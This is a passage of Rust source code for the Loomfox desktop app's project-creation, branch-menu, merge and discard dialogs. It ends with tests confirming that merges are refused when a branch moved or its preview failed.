        form.source = source;
        form.kind = ProjectKind::Code;
        form.folder = None;
        form.trust_hooks = false;
        form.busy = false;
        form.progress = None;
        form.error = None;
        for input in [&form.name, &form.url] {
            input.update(cx, |input, cx| input.set_text("", window, cx));
        }
        cx.notify();
    }

    /// The project's name from its source: the chosen folder's name, or the repository's in a
    /// clone URL ("https://github.com/acme/site.git" → "site").
    fn derived_project_name(&self, cx: &gpui::App) -> Option<String> {
        let form = &self.tasks.new_project;
        match form.source {
            SourceChoice::Existing => {
                form.folder.as_ref()?.file_name().map(|name| name.to_string_lossy().into_owned())
            },
            SourceChoice::Clone => repo_name(&form.url.read(cx).text()),
            SourceChoice::NewRepo | SourceChoice::Plain => None,
        }
    }

    /// The name a clone or an existing folder gets: its source's, with " 2", " 3"… after it when
    /// the company already has a project of that name (or folder).
    fn sourced_project_name(&self, cx: &gpui::App) -> Option<String> {
        let base = self.derived_project_name(cx)?;
        let projects = self.company_view().map(|company| company.projects.as_slice()).unwrap_or_default();
        let taken = |name: &str| {
            let id = loomfox_core::fox::slug(name);
            projects.iter().any(|project| project.name.eq_ignore_ascii_case(name) || project.id == id)
        };
        (1..).map(|n| if n == 1 { base.clone() } else { format!("{base} {n}") }).find(|name| !taken(name))
    }

    /// The URL changed: the line saying the clone's name follows it.
    pub(in crate::shell) fn follow_project_source(&mut self, cx: &mut Context<Self>) {
        cx.notify();
    }

    pub(in crate::shell) fn create_project(&mut self, window: &mut Window, cx: &mut Context<Self>) {
        let Some(company) = self.company_view() else { return };
        let company_path = company.path.clone();
        let form = &self.tasks.new_project;
        // A clone or an existing folder is named for its source (there is no Name field); the
        // others by what was typed.
        let name = match form.source {
            SourceChoice::Clone | SourceChoice::Existing => self.sourced_project_name(cx).unwrap_or_default(),
            SourceChoice::NewRepo | SourceChoice::Plain => form.name.read(cx).text().trim().to_string(),
        };
        let source = match form.source {
            SourceChoice::NewRepo => Source::Init,
            SourceChoice::Clone => Source::Clone(form.url.read(cx).text().trim().to_string()),
            SourceChoice::Existing => match &form.folder {
                Some(folder) => Source::Existing(folder.clone()),
                None => {
                    self.tasks.new_project.error = Some("Choose a folder.".into());
                    cx.notify();
                    return;
                },
            },
            SourceChoice::Plain => Source::Empty,
        };
        // Only where the box showed: a clone, or an existing folder that is a repository.
        let trust_hooks = form.trust_hooks
            && match form.source {
                SourceChoice::Clone => true,
                SourceChoice::Existing => form.kind == ProjectKind::Code,
                SourceChoice::NewRepo | SourceChoice::Plain => false,
            };
        let new = NewProject { name, kind: form.kind, source, lead: None, trust_hooks };
        let root = self.root.clone();
        let numbers = self.loads.numbers();
        self.tasks.new_project.busy = true;
        self.tasks.new_project.error = None;
        self.tasks.new_project.progress = None;
        cx.notify();
        let (sender, receiver) = std::sync::mpsc::channel::<String>();
        let job = cx.background_executor().spawn(async move {
            let made = project::create_project(&company_path, &new, &mut |line| {
                let _ = sender.send(line.to_string());
            })?;
            let read = crate::shell::loads::Read::now(&numbers, root);
            Ok::<_, String>((made, read))
        });
        // Clone progress: the latest line, a few times a second.
        cx.spawn(async move |this, cx| {
            loop {
                cx.background_executor().timer(std::time::Duration::from_millis(250)).await;
                let mut last = None;
                loop {
                    match receiver.try_recv() {
                        Ok(line) => last = Some(line),
                        Err(std::sync::mpsc::TryRecvError::Empty) => break,
                        Err(std::sync::mpsc::TryRecvError::Disconnected) => return,
                    }
                }
                if let Some(line) = last
                    && this
                        .update(cx, |this, cx| {
                            this.tasks.new_project.progress = Some(line);
                            cx.notify();
                        })
                        .is_err()
                {
                    return;
                }
            }
        })
        .detach();
        cx.spawn_in(window, async move |this, cx| {
            let result = job.await;
            let _ = this.update_in(cx, |this, window, cx| {
                this.tasks.new_project.busy = false;
                match result {
                    Ok((made, read)) => {
                        this.tasks.new_project.open = false;
                        this.projects.forms.empty_open = false;
                        this.projects.clone.cloning = None;
                        this.show_read(read, cx);
                        // Added from a group (or with one picked in Clone from GitHub): it joins it.
                        if let Some(group) = this.projects.add_to_group.take() {
                            let id = made.id.clone();
                            this.update_company_ui(move |ui| ui.move_to_group(&id, Some(group)), cx);
                        }
                        if let Some(repo) = made.repo() {
                            let path = this.row_path(&repo).unwrap_or(repo);
                            this.select_worktree(Some(path), window, cx);
                        }
                    },
                    Err(error) if this.projects.forms.empty_open => {
                        // New empty project says why in its own dialog.
                        this.projects.add_to_group = None;
                        this.tasks.new_project.error = Some(error);
                    },
                    Err(error) if this.projects.clone.cloning.is_some() => {
                        // From Clone from GitHub: back there, saying why (a private repo says so).
                        this.projects.add_to_group = None;
                        let url = this.projects.clone.cloning.take().unwrap_or_default();
                        this.projects.clone.open = true;
                        this.projects.clone.error = Some(loomfox_core::github::clone_error(&url, &error));
                    },
                    Err(error) => {
                        this.projects.add_to_group = None;
                        // Browse folder… creates without a dialog: this one says why it didn't.
                        this.tasks.new_project.open = true;
                        this.tasks.new_project.error = Some(error);
                    },
                }
                cx.notify();
            });
        })
        .detach();
    }

    // The task header.

    /// The tab strip's ⋯ actions on the branch the selected worktree's sessions run in: its pull
    /// request, Merge {branch} into {base}…, Copy branch, Discard branch and folder…. Worded
    /// about the branch: Code mode shows no task, though these still update the linked task (a
    /// merge makes it Done) through the task machinery.
    pub(in crate::shell) fn branch_menu_items(&self, mut menu: DropdownMenu, cx: &mut Context<Self>) -> DropdownMenu {
        let Some(row) = self.selected_row() else { return menu };
        let Some(task) = row.task.as_ref() else { return menu };
        let Some(branch) = self.git.get(&row.path).and_then(|status| status.branch.clone()).or_else(|| task.branch.clone()) else {
            return menu;
        };
        let path = row.path.clone();
        let started = row.exists;
        let close = |this: &mut Shell| this.panes.pane_menu = None;
        let active = !matches!(task.status, TaskStatus::Done | TaskStatus::Discarded) && !task.archived;
        menu = menu.separator();
        if let Some(number) = task.pr.filter(|_| started || task.status == TaskStatus::Done) {
            let shown = self.tasks.prs.get(&path);
            let label = shown.map(|pr| pr.short()).unwrap_or_else(|| format!("PR #{number}"));
            let url = shown.map(|pr| pr.url.clone()).filter(|url| !url.is_empty());
            menu = menu.item(MenuItem::new(format!("{label} on GitHub")).on_select(cx.listener(move |this, _, _, cx| {
                close(this);
                // Click checks open no browser.
                let checking = cfg!(feature = "screenshot") && std::env::var_os("LOOMFOX_SCREENSHOT").is_some();
                if let Some(url) = url.as_ref().filter(|_| !checking) {
                    cx.open_url(url);
                }
            })));
        }
        if active && started && task.pr.is_none() {
            let path = path.clone();
            let busy = self.tasks.pr_busy.as_ref() == Some(&path);
            menu = menu.item(MenuItem::new(if busy { t!("panel.opening_pull_request") } else { t!("panel.open_pull_request") }).on_select(
                cx.listener(move |this, _, _, cx| {
                    close(this);
                    this.open_pull_request(path.clone(), cx)
                }),
            ));
        }
        // A branch whose work is on GitHub is merged there, from its pull request.
        if active && started && !task.merges_on_github {
            let path = path.clone();
            menu = menu.item(MenuItem::new(merge_branch_label(&branch, task.base.as_deref())).on_select(cx.listener(
                move |this, _, window, cx| {
                    close(this);
                    this.open_merge(path.clone(), window, cx)
                },
            )));
        }
        {
            let branch = branch.clone();
            menu = menu.item(MenuItem::new(if self.tasks.copied { "Copied" } else { "Copy branch" }).on_select(
                cx.listener(move |this, _, _, cx| {
                    cx.write_to_clipboard(gpui::ClipboardItem::new_string(branch.clone()));
                    this.tasks.copied = true;
                    cx.notify();
                }),
            ));
        }
        if active && started && !task.legacy {
            menu = menu.item(MenuItem::new("Discard branch and folder…").destructive(true).on_select(cx.listener(
                move |this, _, _, cx| {
                    close(this);
                    this.open_discard(path.clone(), cx)
                },
            )));
        }
        menu
    }

    // Dialogs.

    /// New project's choices, fields and buttons: in the dialog, and inline in a company with no
    /// projects (`inline`: no Cancel).
    /// The add-project dialogs' body and footer: Clone from URL (the URL, the name it gives, the
    /// hooks box), Create new project (a name, git repository or plain folder), or, after Browse
    /// folder… failed, why.
    pub(in crate::shell) fn new_project_form(&self, theme: &Theme, cx: &mut Context<Self>) -> (Div, Div) {
        let form = &self.tasks.new_project;
        let field = |label: &'static str, input: AnyElement| {
            div().flex_1().min_w_0().flex().flex_col().gap_2().child(Label::new(label)).child(input)
        };
        let hooks = Checkbox::new("np-trust-hooks", form.trust_hooks)
            .label("Run this repository's own git hooks and filters")
            .description("Leave this off for code you don't know. Git still works; tasks just skip the repository's hooks and filters.")
            .on_toggle({
                let this = cx.entity().downgrade();
                move |on, _, cx| {
                    let on = *on;
                    let _ = this.update(cx, |this, cx| {
                        this.tasks.new_project.trust_hooks = on;
                        cx.notify();
                    });
                }
            });
        let hooks = div()
            .on_children_prepainted(|bounds, _, _| {
                if let Some(bounds) = bounds.first() {
                    crate::probe::record("np-trust-hooks", *bounds);
                }
            })
            .child(hooks);
        let named = self.sourced_project_name(cx).map(|name| {
            div()
                .text_sm()
                .text_color(theme.muted_foreground)
                .child(format!("Named {name}. Rename it any time from the project menu."))
        });
        let kinds = [(SourceChoice::NewRepo, "Git repository"), (SourceChoice::Plain, "Plain folder")];
        let kind_choice = div()
            .flex()
            .p(px(3.0))
            .rounded(px(8.0))
            .border_1()
            .border_color(theme.border)
            .bg(theme.background)
            .on_children_prepainted(|bounds, _, _| crate::probe::record_all("np-kind-", &bounds))
            .children(kinds.into_iter().enumerate().map(|(ix, (choice, label))| {
                let on = form.source == choice;
                div()
                    .id(("np-kind", ix))
                    .flex_1()
                    .h(px(28.0))
                    .flex()
                    .items_center()
                    .justify_center()
                    .rounded(px(6.0))
                    .text_sm()
                    .cursor_pointer()
                    .when(on, |this| this.bg(brand::panel_raised()).font_weight(FontWeight::MEDIUM))
                    .when(!on, |this| this.text_color(theme.muted_foreground))
                    .on_click(cx.listener(move |this, _, _, cx| {
                        let form = &mut this.tasks.new_project;
                        form.source = choice;
                        form.kind = if choice == SourceChoice::Plain { ProjectKind::Folder } else { ProjectKind::Code };
                        cx.notify();
                    }))
                    .child(label)
            }));
        let kind_hint = if form.source == SourceChoice::Plain {
            "Files without git: notes, research, designs."
        } else {
            "An empty git repository with a README, in your Loomfox folder."
        };
        let fields: AnyElement = match form.source {
            SourceChoice::Clone => div()
                .flex()
                .flex_col()
                .gap_3()
                .child(field("Repository URL", form.url.clone().into_any_element()))
                .children(named)
                .child(hooks)
                .into_any_element(),
            SourceChoice::NewRepo | SourceChoice::Plain => div()
                .flex()
                .flex_col()
                .gap_3()
                .child(field("Name", form.name.clone().into_any_element()))
                .child(kind_choice)
                .child(div().text_xs().text_color(theme.muted_foreground).child(kind_hint))
                .into_any_element(),
            SourceChoice::Existing => div()
                .text_sm()
                .text_color(theme.muted_foreground)
                .child(match &form.folder {
                    Some(folder) => format!("Loomfox couldn't add {}.", crate::shell::display_path(folder)),
                    None => "Loomfox couldn't add that folder.".into(),
                })
                .into_any_element(),
        };
        let body = div()
            .flex()
            .flex_col()
            .gap_4()
            .on_children_prepainted(|bounds, _, _| crate::probe::record_all("np-section-", &bounds))
            .child(fields)
            .when_some(form.progress.clone().filter(|_| form.busy), |this, line| {
                this.child(
                    div()
                        .truncate()
                        .font_family(crate::tokens::fonts::SANS).font_features(crate::tokens::fonts::numeric())
                        .text_xs()
                        .text_color(theme.muted_foreground)
                        .child(line),
                )
            })
            .when_some(form.error.clone(), |this, error| this.child(error_box(error, theme)));
        let existing = form.source == SourceChoice::Existing;
        let label = match (form.busy, form.source) {
            (true, SourceChoice::Clone) => "Cloning…",
            (true, _) => "Creating…",
            (false, SourceChoice::Clone) => "Clone",
            (false, _) => "Create project",
        };
        let footer = div()
            .flex()
            .items_center()
            .gap_2()
            .on_children_prepainted(|bounds, _, _| crate::probe::record_all("np-footer-", &bounds))
            .child(Button::new("np-cancel", if existing { "Close" } else { "Cancel" }).variant(ButtonVariant::Outline).on_click(
                cx.listener(|this, _, _, cx| {
                    this.tasks.new_project.open = false;
                    cx.notify();
                }),
            ))
            .when(!existing, |this| {
                this.child(crate::shell::pages::onboarding::pill_button(
                    "np-create",
                    label.into(),
                    false,
                    cx.listener(|this, _, window, cx| {
                        if !this.tasks.new_project.busy {
                            this.create_project(window, cx);
                        }
                    }),
                ))
            });
        (body, footer)
    }

    pub(in crate::shell) fn new_project_dialog(&self, theme: &Theme, cx: &mut Context<Self>) -> AnyElement {
        let form = &self.tasks.new_project;
        let (body, footer) = self.new_project_form(theme, cx);
        let company = self.company_view().map(|c| c.name.clone()).unwrap_or_default();
        let (title, line, focus) = match form.source {
            SourceChoice::Clone => (
                "Clone from URL",
                format!("A copy of a repository, as a project in {company}. GitHub, GitLab and Bitbucket links all work."),
                form.url.read(cx).focus_handle(cx),
            ),
            SourceChoice::Existing => ("Add folder", String::new(), form.name.read(cx).focus_handle(cx)),
            SourceChoice::NewRepo | SourceChoice::Plain => (
                "Create new project",
                format!("An empty project in {company}'s folder."),
                form.name.read(cx).focus_handle(cx),
            ),
        };
        Dialog::new("new-project", form.open)
            .width(px(480.0))
            .initial_focus(focus)
            .title(title)
            .description(line)
            .on_open_change(cx.listener(|this, open: &bool, _, cx| {
                if !*open {
                    this.tasks.new_project.open = false;
                    cx.notify();
                }
            }))
            .child(body)
            .footer(footer)
            .into_any_element()
    }

    pub(in crate::shell) fn merge_dialog(&self, theme: &Theme, cx: &mut Context<Self>) -> AnyElement {
        let form = &self.tasks.merge;
        let row = self.company_view().and_then(|company| company.rows.iter().find(|row| row.path == form.path));
        // Code mode's: worded about the branch, never the task.
        let branch = self
            .git
            .get(&form.path)
            .and_then(|status| status.branch.clone())
            .or_else(|| row.and_then(|row| row.task.as_ref()).and_then(|task| task.branch.clone()))
            .unwrap_or_default();
        // The commit message uncommitted work gets.
        let title = row.and_then(|row| row.task.as_ref()).map(|task| task.title.clone()).unwrap_or_default();
        let base = form.base.clone();
        const LIST_SHOWN: usize = 5;
        let list = |items: &[String], empty: &'static str| {
            div()
                .flex()
                .flex_col()
                .gap(px(2.0))
                .max_h(px(140.0))
                .overflow_hidden()
                .font_family(crate::tokens::fonts::SANS).font_features(crate::tokens::fonts::numeric())
                .text_xs()
                .when(items.is_empty(), |this| this.text_color(theme.muted_foreground).child(empty))
                // As many as fit the list's height whole (they squeezed into each other at 12);
                // the diff below shows every file.
                .children(items.iter().take(LIST_SHOWN).map(|item| div().flex_none().truncate().child(item.clone())))
                .when(items.len() > LIST_SHOWN, |this| {
                    this.child(div().flex_none().text_color(theme.muted_foreground).child(format!("and {} more", items.len() - LIST_SHOWN)))
                })
        };
        let body = div()
            .flex()
            .flex_col()
            .gap_4()
            .child(
                div()
                    .flex()
                    .flex_col()
                    .gap_2()
                    .child(Label::new("Commits"))
                    .child(list(&form.commits, "No commits yet")),
            )
            .child(
                div().flex().flex_col().gap_2().child(Label::new("Files")).child(list(&form.files, "No changed files")),
            )
            // Every line the merge puts on the base, as Review changes draws it, in its own
            // scrolled box. Until it is drawn, Merge waits.
            .when(form.needs_reviewed, |this| {
                let area = div()
                    .id("merge-diff")
                    .max_h(px(merge_diff_height(form.viewport_h)))
                    .overflow_y_scroll()
                    .font_family(crate::tokens::fonts::SANS)
                    .font_features(crate::tokens::fonts::numeric());
                match &form.diff {
                    Some(diff) => this.child(area.child(diff.clone())),
                    None if form.busy => this.child(
                        area.text_sm()
                            .text_color(theme.muted_foreground)
                            .child(t!("diff.reading", base = base.clone().unwrap_or_else(|| t!("diff.its_base").into_owned())).into_owned()),
                    ),
                    None => this,
                }
            })
            .when(!form.dirty.is_empty(), |this| {
                this.child(
                    Checkbox::new("merge-commit-all", form.commit_all)
                        .label(format!("Commit all ({} uncommitted)", form.dirty.len()))
                        .description(format!("Commits them first with the message \"{title}\"."))
                        .on_toggle({
                            let this = cx.entity().downgrade();
                            move |on, _, cx| {
                                let on = *on;
                                let _ = this.update(cx, |this, cx| {
                                    this.tasks.merge.commit_all = on;
                                    cx.notify();
                                });
                            }
                        }),
                )
            })
            .when_some(form.error.clone(), |this, error| this.child(error_box(error, theme)));
        let blocked = form.busy
            || !form.previewed
            || (!form.dirty.is_empty() && !form.commit_all)
            || (form.needs_reviewed && form.reviewed.is_none())
            || !form.diff_ready();
        let footer = div()
            .flex()
            .gap_2()
            .on_children_prepainted(|bounds, _, _| crate::probe::record_all("merge-footer-", &bounds))
            .child(Button::new("merge-cancel", "Cancel").variant(ButtonVariant::Outline).on_click(cx.listener(
                |this, _, _, cx| {
                    this.tasks.merge.open = false;
                    cx.notify();
                },
            )))
            .child(
                Button::new("merge-confirm", if form.busy { "Merging…" } else { "Merge" })
                    .disabled(blocked)
                    .on_click(cx.listener(|this, _, window, cx| this.confirm_merge(window, cx))),
            );
        Dialog::new("merge-task", form.open)
            // Wide enough to read a diff's lines (they wrap past this).
            .width(px(if form.needs_reviewed { 820.0 } else { 520.0 }))
            .title(merge_branch_label(&branch, base.as_deref()).trim_end_matches('…').to_string())
            .description(format!("{branch} joins {}; its folder and branch are removed.", base.as_deref().unwrap_or("its base branch")))
            .on_open_change(cx.listener(|this, open: &bool, _, cx| {
                if !*open {
                    this.tasks.merge.open = false;
                    cx.notify();
                }
            }))
            .child(body)
            .footer(footer)
            .into_any_element()
    }

    pub(in crate::shell) fn discard_dialog(&self, theme: &Theme, cx: &mut Context<Self>) -> AnyElement {
        let form = &self.tasks.discard;
        let row = self.company_view().and_then(|company| company.rows.iter().find(|row| row.path == form.path));
        let task = row.and_then(|row| row.task.as_ref());
        let title = task.map(|task| task.title.clone()).unwrap_or_default();
        let branch = task.and_then(|task| task.branch.clone()).filter(|_| row.is_some_and(|row| row.exists));
        // Code mode asks about the branch and its folder; Companies about the task.
        let code = self.mode == crate::shell::CODE_MODE;
        let what = match &branch {
            Some(branch) if code => format!("The folder and the branch {branch} are deleted."),
            Some(branch) => format!("Its folder and the branch {branch} are deleted. To keep the branch, archive it instead."),
            None => "It moves out of the list; nothing else changes.".into(),
        };
        let heading = match &branch {
            Some(branch) if code => format!("Discard {branch} and its folder?"),
            _ => format!("Discard \"{title}\"?"),
        };
        let forcing = !form.dirty.is_empty() || form.unmerged.is_some();
        let body = div()
            .flex()
            .flex_col()
            .gap_3()
            .child(div().text_sm().text_color(theme.muted_foreground).child(what))
            .when_some(form.unmerged.clone(), |this, (branch, commits)| {
                let s = if commits == 1 { "" } else { "s" };
                // A plain div wraps; a Label keeps to one line.
                this.child(div().text_sm().font_weight(FontWeight::MEDIUM).child(format!(
                    "{branch} has {commits} commit{s} its base doesn't. Discard anyway deletes {} too (git branch -D).",
                    if commits == 1 { "it" } else { "them" }
                )))
            })
            .when(!form.dirty.is_empty(), |this| {
                this.child(Label::new(format!("{} uncommitted, lost too:", form.dirty.len()))).child(
                    div()
                        .flex()
                        .flex_col()
                        .gap(px(2.0))
                        .font_family(crate::tokens::fonts::SANS).font_features(crate::tokens::fonts::numeric())
                        .text_xs()
                        .children(form.dirty.iter().take(12).map(|file| div().truncate().child(file.clone()))),
                )
            })
            .when_some(form.error.clone(), |this, error| this.child(error_box(error, theme)));
        let footer = div()
            .flex()
            .gap_2()
            .on_children_prepainted(|bounds, _, _| crate::probe::record_all("discard-footer-", &bounds))
            .child(Button::new("discard-cancel", "Keep it").variant(ButtonVariant::Outline).on_click(cx.listener(
                |this, _, _, cx| {
                    this.tasks.discard.open = false;
                    cx.notify();
                },
            )))
            .child(
                Button::new("discard-confirm", if forcing { "Discard anyway" } else { "Discard" })
                    .variant(ButtonVariant::Destructive)
                    .disabled(form.busy)
                    .on_click(cx.listener(|this, _, window, cx| this.confirm_discard(window, cx))),
            );
        Dialog::new("discard-task", form.open)
            .width(px(480.0))
            .title(heading)
            .on_open_change(cx.listener(|this, open: &bool, _, cx| {
                if !*open {
                    this.tasks.discard.open = false;
                    cx.notify();
                }
            }))
            .child(body)
            .footer(footer)
            .into_any_element()
    }
}

/// The core task a row stands for, as far as diff and merge preview need it.
/// The repository's name in a clone URL: "https://github.com/acme/site.git" and
/// "git@github.com:acme/site" → "site".
pub(in crate::shell) fn repo_name(url: &str) -> Option<String> {
    let last = url.trim().trim_end_matches(['/', '\\']).rsplit(['/', '\\', ':']).next()?;
    let name = last.strip_suffix(".git").unwrap_or(last);
    (!name.is_empty() && !name.contains(' ')).then(|| name.to_string())
}

fn task_of(row: &WorktreeRow, info: &TaskRow) -> task::Task {
    task::Task {
        key: info.key.clone(),
        n: info.n,
        id: info.id.clone(),
        goal: info.goal,
        parent: info.parent.clone(),
        deps: info.deps.clone(),
        labels: Vec::new(),
        reviewer: None,
        by: None,
        started_at: None,
        blocked: info.blocked.clone(),
        stem: String::new(),
        title: info.title.clone(),
        status: info.status,
        fox: row.fox.clone(),
        agent: info.agent.clone(),
        base: info.base.clone(),
        branch: info.branch.clone(),
        created: String::new(),
        updated: String::new(),
        merged_commit: None,
        pr: info.pr,
        merges_on_github: info.merges_on_github,
        body: info.body.clone(),
        dir: row.path.clone(),
        file: None,
        legacy: info.legacy,
        archived: info.archived,
    }
}

/// A task's first prompt: its title, and its body when it has one.
pub(in crate::shell) fn task_prompt(title: &str, body: &str) -> String {
    if body.trim().is_empty() { title.to_string() } else { format!("{title}\n\n{}", body.trim()) }
}

/// The merge dialog's title: "Merge into main", or "Merge" while its base isn't known.
/// The ⋯ item that merges a worktree's branch: "Merge test_fox/bright-heron into main…".
fn merge_branch_label(branch: &str, base: Option<&str>) -> String {
    match base {
        Some(base) => format!("Merge {branch} into {base}…"),
        None => format!("Merge {branch}…"),
    }
}

#[cfg(test)]
mod tests {
    use super::{merge_branch_label, repo_name};

    #[test]
    fn the_merge_dialog_names_the_real_base_or_none() {
        assert_eq!(merge_branch_label("test_fox/bright-heron", Some("trunk")), "Merge test_fox/bright-heron into trunk…");
        assert_eq!(merge_branch_label("test_fox/bright-heron", None), "Merge test_fox/bright-heron…");
    }

    /// The bug: Merge from a task's menu had no reviewed spot, so it merged whatever the branch
    /// held when its job ran.
    mod merging {
        use crate::shell::Shell;
        use gpui::{AppContext as _, TestAppContext, VisualTestContext};
        use loomfox_core::project::{NewProject, ProjectKind, Source, create_project};
        use loomfox_core::task::{self, NewTask};

        fn git(dir: &std::path::Path, args: &[&str]) {
            let done = std::process::Command::new("git")
                .args(["-c", "user.name=Loomfox Test", "-c", "user.email=test@loomfox.invalid", "-c", "commit.gpgsign=false"])
                .args(args)
                .current_dir(dir)
                .output()
                .unwrap();
            assert!(done.status.success(), "git {args:?}: {}", String::from_utf8_lossy(&done.stderr));
        }

        #[gpui::test]
        fn a_merge_from_the_menu_is_refused_when_the_branch_moved_after_the_form_opened(cx: &mut TestAppContext) {
            let dir = tempfile::tempdir().unwrap();
            let root = dir.path().join("loomfox");
            let company = root.join("globes/demo/companies/opn");
            std::fs::create_dir_all(&company).unwrap();
            std::fs::write(root.join("globes/demo/globe.toml"), "name = \"demo\"\n").unwrap();
            std::fs::write(company.join("company.toml"), "name = \"Opensource\"\nprefix = \"OPN\"\n").unwrap();
            let new = NewProject { name: "Booking".into(), kind: ProjectKind::Code, source: Source::Init, lead: None, trust_hooks: false };
            let project = create_project(&company, &new, &mut |_| {}).unwrap();
            let repo = project.path.join("repo");
            let made = task::create(&project, &NewTask { title: "Add terms".into(), ..NewTask::default() }).unwrap();
            let made = task::start(&project, &made).unwrap();
            std::fs::write(made.dir.join("terms.md"), "# Terms\n").unwrap();
            git(&made.dir, &["add", "."]);
            git(&made.dir, &["commit", "-qm", "Terms"]);
            let main_before = loomfox_core::git::commit_of(&repo, "main").unwrap();

            cx.update(crate::tokens::theme::init);
            let at = root.clone();
            let (shell, cx): (_, &mut VisualTestContext) = cx.add_window_view(move |window, cx| Shell::new(Some(at), "Menlo".into(), window, cx));
            cx.run_until_parked();
            let path = shell.read_with(cx, |shell, _| {
                shell.company_view().unwrap().rows.iter().find(|row| row.task.as_ref().is_some_and(|task| task.key == made.key)).map(|row| row.path.clone())
            });
            let path = path.expect("the task's row");
            shell.update_in(cx, |shell, window, cx| shell.open_merge(path.clone(), window, cx));
            cx.run_until_parked();
            shell.read_with(cx, |shell, _| {
                assert!(shell.tasks.merge.needs_reviewed);
                assert!(shell.tasks.merge.reviewed.is_some(), "bound to where it stood as the preview was read");
                assert_eq!(shell.tasks.merge.error, None);
            });
            // The bot commits more while the dialog is open.
            std::fs::write(made.dir.join("terms.md"), "# Terms, and more\n").unwrap();
            git(&made.dir, &["commit", "-qam", "More"]);
            shell.update_in(cx, |shell, window, cx| shell.confirm_merge(window, cx));
            cx.run_until_parked();
            shell.read_with(cx, |shell, _| {
                assert!(shell.tasks.merge.open, "still open, saying why");
                assert_eq!(shell.tasks.merge.error.as_deref(), Some(t!("diff.merge_moved").as_ref()));
            });
            assert_eq!(loomfox_core::git::commit_of(&repo, "main").unwrap(), main_before, "nothing merged");
            assert!(made.dir.exists());
        }

        /// The bug: the need for a reviewed spot was cleared on open and set again only when
        /// the preview worked, so a failed preview left Merge free to merge anything.
        #[gpui::test]
        fn a_merge_whose_preview_failed_merges_nothing(cx: &mut TestAppContext) {
            let dir = tempfile::tempdir().unwrap();
            let root = dir.path().join("loomfox");
            let company = root.join("globes/demo/companies/opn");
            std::fs::create_dir_all(&company).unwrap();
            std::fs::write(root.join("globes/demo/globe.toml"), "name = \"demo\"\n").unwrap();
            std::fs::write(company.join("company.toml"), "name = \"Opensource\"\nprefix = \"OPN\"\n").unwrap();
            let new = NewProject { name: "Booking".into(), kind: ProjectKind::Code, source: Source::Init, lead: None, trust_hooks: false };
            let project = create_project(&company, &new, &mut |_| {}).unwrap();
            let repo = project.path.join("repo");
            let made = task::create(&project, &NewTask { title: "Add terms".into(), ..NewTask::default() }).unwrap();
            let made = task::start(&project, &made).unwrap();
            std::fs::write(made.dir.join("terms.md"), "# Terms\n").unwrap();
            git(&made.dir, &["add", "."]);
            git(&made.dir, &["commit", "-qm", "Terms"]);
            let main_before = loomfox_core::git::commit_of(&repo, "main").unwrap();
            cx.update(crate::tokens::theme::init);
            let at = root.clone();
            let (shell, cx): (_, &mut VisualTestContext) = cx.add_window_view(move |window, cx| Shell::new(Some(at), "Menlo".into(), window, cx));
            cx.run_until_parked();
            let path = shell.read_with(cx, |shell, _| {
                shell.company_view().unwrap().rows.iter().find(|row| row.task.as_ref().is_some_and(|task| task.key == made.key)).map(|row| row.path.clone())
            });
            let path = path.expect("the task's row");
            // Its branch is gone from under it: the preview fails.
            let branch = made.branch.clone().unwrap();
            git(&made.dir, &["checkout", "-q", "--detach"]);
            git(&repo, &["branch", "-q", "-D", &branch]);
            shell.update_in(cx, |shell, window, cx| shell.open_merge(path.clone(), window, cx));
            cx.run_until_parked();
            shell.read_with(cx, |shell, _| {
                assert!(shell.tasks.merge.error.is_some(), "the preview failed");
                assert!(shell.tasks.merge.needs_reviewed, "still needs a reviewed spot");
                assert!(shell.tasks.merge.reviewed.is_none());
            });
            shell.update_in(cx, |shell, window, cx| shell.confirm_merge(window, cx));
            cx.run_until_parked();
            assert_eq!(loomfox_core::git::commit_of(&repo, "main").unwrap(), main_before, "nothing merged");
            shell.read_with(cx, |shell, _| assert_eq!(shell.tasks.merge.error.as_deref(), Some(t!("diff.merge_moved").as_ref())));
        }

        /// A company with one code project, a started task with a commit, and the shell on it.
        fn booking(cx: &mut TestAppContext) -> (tempfile::TempDir, loomfox_core::Project, task::Task, std::path::PathBuf) {
            let dir = tempfile::tempdir().unwrap();
            let root = dir.path().join("loomfox");
            let company = root.join("globes/demo/companies/opn");
            std::fs::create_dir_all(&company).unwrap();
            std::fs::write(root.join("globes/demo/globe.toml"), "name = \"demo\"\n").unwrap();
            std::fs::write(company.join("company.toml"), "name = \"Opensource\"\nprefix = \"OPN\"\n").unwrap();
            let new = NewProject { name: "Booking".into(), kind: ProjectKind::Code, source: Source::Init, lead: None, trust_hooks: false };
            let project = create_project(&company, &new, &mut |_| {}).unwrap();
            let made = task::create(&project, &NewTask { title: "Add terms".into(), ..NewTask::default() }).unwrap();
            let made = task::start(&project, &made).unwrap();
            std::fs::write(made.dir.join("terms.md"), "# Terms\n").unwrap();
            git(&made.dir, &["add", "."]);
            git(&made.dir, &["commit", "-qm", "Terms"]);
            cx.update(crate::tokens::theme::init);
            (dir, project, made, root)
        }

        fn row_of(shell: &gpui::Entity<Shell>, key: &str, cx: &mut VisualTestContext) -> std::path::PathBuf {
            let path = shell.read_with(cx, |shell, _| {
                shell.company_view().unwrap().rows.iter().find(|row| row.task.as_ref().is_some_and(|task| task.key == key)).map(|row| row.path.clone())
            });
            path.expect("the task's row")
        }

        /// The bug: whether Merge needed a reviewed spot also asked whether the task's folder
        /// was there, so with the folder gone Merge took the branch with nothing reviewed.
        #[gpui::test]
        fn a_merge_of_a_task_whose_folder_is_gone_merges_nothing(cx: &mut TestAppContext) {
            let (_dir, project, made, root) = booking(cx);
            let repo = project.path.join("repo");
            let main_before = loomfox_core::git::commit_of(&repo, "main").unwrap();
            let (shell, cx): (_, &mut VisualTestContext) = cx.add_window_view(move |window, cx| Shell::new(Some(root), "Menlo".into(), window, cx));
            cx.run_until_parked();
            let path = row_of(&shell, &made.key, cx);
            // Its folder is deleted from under it; its branch stays.
            std::fs::remove_dir_all(&made.dir).unwrap();
            shell.update_in(cx, |shell, window, cx| shell.open_merge(path.clone(), window, cx));
            cx.run_until_parked();
            shell.read_with(cx, |shell, _| {
                let form = &shell.tasks.merge;
                assert!(form.needs_reviewed, "a code project's merge needs a reviewed spot, folder or not");
                assert!(form.reviewed.is_none() && !form.previewed);
                assert!(form.error.is_some(), "says why");
            });
            shell.update_in(cx, |shell, window, cx| shell.confirm_merge(window, cx));
            cx.run_until_parked();
            assert_eq!(loomfox_core::git::commit_of(&repo, "main").unwrap(), main_before, "nothing merged");
            assert!(loomfox_core::git::has_branch(&repo, made.branch.as_deref().unwrap()), "its branch is still there");
            shell.read_with(cx, |shell, _| assert!(shell.tasks.merge.open, "still open, saying why"));
        }

